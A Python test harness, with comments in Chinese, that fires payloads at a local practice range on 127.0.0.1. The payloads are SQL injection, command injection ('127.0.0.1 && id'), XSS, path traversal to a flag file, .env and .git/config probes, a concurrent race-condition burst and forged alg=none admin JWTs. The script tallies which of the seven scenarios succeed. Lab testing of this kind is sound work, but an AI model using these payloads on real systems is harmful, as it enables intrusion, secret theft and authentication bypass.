"""真打靶场 v3：用"能真打中"的载荷（不追求绕 WAF，只求真效果）。

这版回答一个问题：工程产出的载荷，在**没有 WAF 的真站**上，还能不能用？
"""

from __future__ import annotations

import concurrent.futures
import importlib.util
import json
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
ROOT = Path(__file__).resolve().parent
BASE = "http://127.0.0.1:8765"


def get(path: str, timeout=5):
    try:
        with urllib.request.urlopen(BASE + path, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:80]


def post(path: str, body: str, headers=None, timeout=5):
    req = urllib.request.Request(BASE + path, data=body.encode(),
                                 headers=headers or {"Content-Type": "application/json"},
                                 method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:80]


def stats() -> dict:
    c, b = get("/stats")
    return json.loads(b) if c == 200 else {}


# ---- 4 类"一定能打中"的载荷（真站语义） ----
REAL = {
    "sqli": ["1 OR 1=1", "1 OR 2>1", "1 OR id>1", "1 OR true"],
    "cmdi": ["127.0.0.1 && id", "127.0.0.1 & ver", "127.0.0.1 && dir",
             "127.0.0.1 & echo hi", "127.0.0.1 && cd ."],
    "xss": ["<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>",
            "<script>alert(1)</script>", "\" onmouseover=\"alert(1)"],
    "file": ["../_secret/flag.txt", "..%2f_secret%2fflag.txt",
             "..\\_secret\\flag.txt", "_secret/flag.txt"],
    "infoleak": [".git/config", ".env", "_secret/flag.txt", ".svn/entries"],
    "race": [json.dumps({"item": 1, "qty": 2})] * 10,
    "jwt": [
        # alg=none + 空签名
        "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjEsInJvbGUiOiJhZG1pbiJ9.",
        # HS256 + 空签名
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjEsInJvbGUiOiJhZG1pbiJ9.",
    ],
}


def test_sqli():
    for p in REAL["sqli"]:
        c, b = get("/sqli?q=" + urllib.parse.quote(p))
        if c == 200:
            try:
                rows = json.loads(b)
                if any(r[0] != 1 for r in rows):
                    return True, f"{p} -> {b[:60]}"
            except Exception:
                pass
    return False, ""


def test_cmdi():
    before = stats().get("cmdi", 0)
    for p in REAL["cmdi"]:
        get("/ping?host=" + urllib.parse.quote(p))
    after = stats().get("cmdi", 0)
    return after > before, f"{before}->{after}"


def test_xss():
    before = stats().get("xss", 0)
    for p in REAL["xss"]:
        get("/search?q=" + urllib.parse.quote(p))
    after = stats().get("xss", 0)
    return after > before, f"{before}->{after}"


def test_file():
    for p in REAL["file"]:
        c, b = get("/file?name=" + urllib.parse.quote(p))
        if c == 200 and "FLAG" in b:
            return True, f"{p} -> {b.strip()[:40]}"
    return False, ""


def test_infoleak():
    for p in REAL["infoleak"]:
        c, b = get("/static/" + p)
        if c == 200:
            return True, f"{p} -> {b.strip()[:40]}"
    return False, ""


def test_race():
    before = stats().get("race", 0)
    def one(_):
        return post("/buy", json.dumps({"item": 1, "qty": 2}))[0]
    with concurrent.futures.ThreadPoolExecutor(10) as ex:
        list(ex.map(one, range(10)))
    after = stats().get("race", 0)
    return after > before, f"{before}->{after}"


def test_jwt():
    for p in REAL["jwt"]:
        c, b = post("/auth", "", {"Authorization": f"Bearer {p}"})
        if c == 200 and "true" in b:
            return True, b[:60]
    return False, ""


TESTS = {"sqli": test_sqli, "cmdi": test_cmdi, "xss": test_xss,
         "file": test_file, "infoleak": test_infoleak, "race": test_race,
         "jwt": test_jwt}


def main() -> int:
    if get("/health")[0] != 200:
        print("靶场未启动")
        return 2
    print("=" * 62)
    print("真站打点：7 个场景，用'真语义'载荷（不绕 WAF）")
    print("=" * 62)
    ok = 0
    rows = {}
    for k, fn in TESTS.items():
        try:
            r, ev = fn()
        except Exception as e:
            r, ev = False, str(e)[:40]
        rows[k] = {"ok": r, "evidence": ev}
        ok += 1 if r else 0
        print(f"  {'PASS' if r else 'FAIL':5} {k:10} {ev}")
    print("=" * 62)
    print(f"  命中 {ok}/7")
    print("\n注：这 7 个是'真站语义'载荷；第 1 节的 144/160 是'绕 WAF'载荷。")
    print("    两者不是一回事——前者求效果，后者求绕过。")
    (ROOT / "real_target2.json").write_text(json.dumps(rows, ensure_ascii=False, indent=1), encoding="utf-8")
    return 0


if __name__ == "__main__":
    sys.exit(main())
